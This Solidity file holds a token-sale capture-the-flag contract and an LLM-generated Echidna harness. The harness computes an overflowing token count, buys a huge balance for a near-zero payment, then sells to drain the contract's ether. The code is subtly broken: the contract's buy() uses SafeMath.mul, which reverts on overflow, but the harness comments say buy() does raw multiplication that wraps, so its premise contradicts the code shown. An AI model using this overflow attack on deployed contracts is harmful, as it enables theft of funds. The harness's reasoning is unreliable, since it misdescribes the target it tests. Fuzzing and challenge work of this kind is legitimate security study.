pragma solidity ^0.4.21;

library SafeMath {
    function mul(uint256 a, uint256 b) internal pure returns (uint256) {
        if (a == 0) {
            return 0;
        }
        uint256 c = a * b;
        require(c / a == b);
        return c;
    }

    function sub(uint256 a, uint256 b) internal pure returns (uint256) {
        require(b <= a);
        return a - b;
    }

    function add(uint256 a, uint256 b) internal pure returns (uint256) {
        uint256 c = a + b;
        require(c >= a);
        return c;
    }
}

contract TokenSaleChallenge {
    using SafeMath for uint256;

    mapping(address => uint256) public balanceOf;
    uint256 constant PRICE_PER_TOKEN = 1 ether;

    function TokenSaleChallenge(address _player) public payable {
        require(msg.value == 1 ether);
    }

    function isComplete() public view returns (bool) {
        return address(this).balance < 1 ether;
    }

    function buy(uint256 numTokens) public payable {
        require(msg.value == numTokens.mul(PRICE_PER_TOKEN));
        balanceOf[msg.sender] = balanceOf[msg.sender].add(numTokens);
    }

    function sell(uint256 numTokens) public {
        require(balanceOf[msg.sender] >= numTokens);

        balanceOf[msg.sender] = balanceOf[msg.sender].sub(numTokens);
        msg.sender.transfer(numTokens.mul(PRICE_PER_TOKEN));
    }
}

// ===== AUTO-GENERATED ECHIDNA HARNESS (LLM) =====
// [pragma removed -- file already declares one]

contract Deployer {
    TokenSaleChallenge public target;
    constructor() public payable {
        // forward whatever ether we received straight into the target's constructor
        target = (new TokenSaleChallenge).value(msg.value)(address(this));
    }
}

contract EchidnaHarness {
    TokenSaleChallenge public target;
    uint256 public numTokens;
    uint256 public costWrapped;

    constructor() public payable {
        require(msg.value >= 2 ether, "SETUP: harness needs funds");

        // deploy target with exactly 1 ether (its constructor requires msg.value == 1 ether)
        Deployer d = (new Deployer).value(1 ether)();
        target = d.target();

        // ---- drive the overflow boundary explicitly ----
        // MAX = 2**256 - 1 (0.4.x-safe way to write it)
        uint256 MAX = uint256(0) - 1;
        // smallest numTokens whose product with PRICE_PER_TOKEN (1 ether) wraps around
        numTokens = MAX / 1 ether + 1;
        // this multiplication wraps in 0.4.x (no overflow checks) exactly the same way
        // it will wrap inside target.buy()'s own `numTokens * PRICE_PER_TOKEN`
        costWrapped = numTokens * 1 ether;

        // sanity: the wrapped cost must be tiny (far less than what numTokens "should" cost)
        require(costWrapped < 1 ether, "SETUP: no overflow wrap produced");
        require(address(this).balance >= costWrapped, "SETUP: insufficient funds for buy");
        require(numTokens > 1e30, "SETUP: numTokens not huge enough to prove overflow");
    }

    function attack() public {
        uint256 before = target.balanceOf(address(this));

        // buy an astronomically large number of tokens for a tiny (wrapped) payment
        target.buy.value(costWrapped)(numTokens);

        uint256 afterBuy = target.balanceOf(address(this));

        // SAFE world: no overflow -> this call would revert (require(msg.value == numTokens*PRICE) fails
        //             for real math), so we'd never reach here with a huge balance.
        // BUGGY world: overflow wraps the multiplication -> msg.value check passes with our tiny
        //             costWrapped, and balanceOf[this] jumps to the huge numTokens value.
        // The assertion below must hold if safe, and FAIL if the overflow bug is present.
        assert(afterBuy < 1e30);

        // extra proof: with such a huge balance, selling even 1 token should be forbidden by
        // any correctly priced/backed contract, but here it succeeds and drains the target.
        uint256 contractBalBefore = address(target).balance;
        target.sell(1);
        uint256 contractBalAfter = address(target).balance;
        // if the overflow-inflated balance let us sell, the contract's balance must have dropped
        // by 1 ether while we paid almost nothing to acquire the tokens -- assert this never happens
        assert(!(afterBuy >= 1e30 && contractBalAfter < contractBalBefore));
    }
}
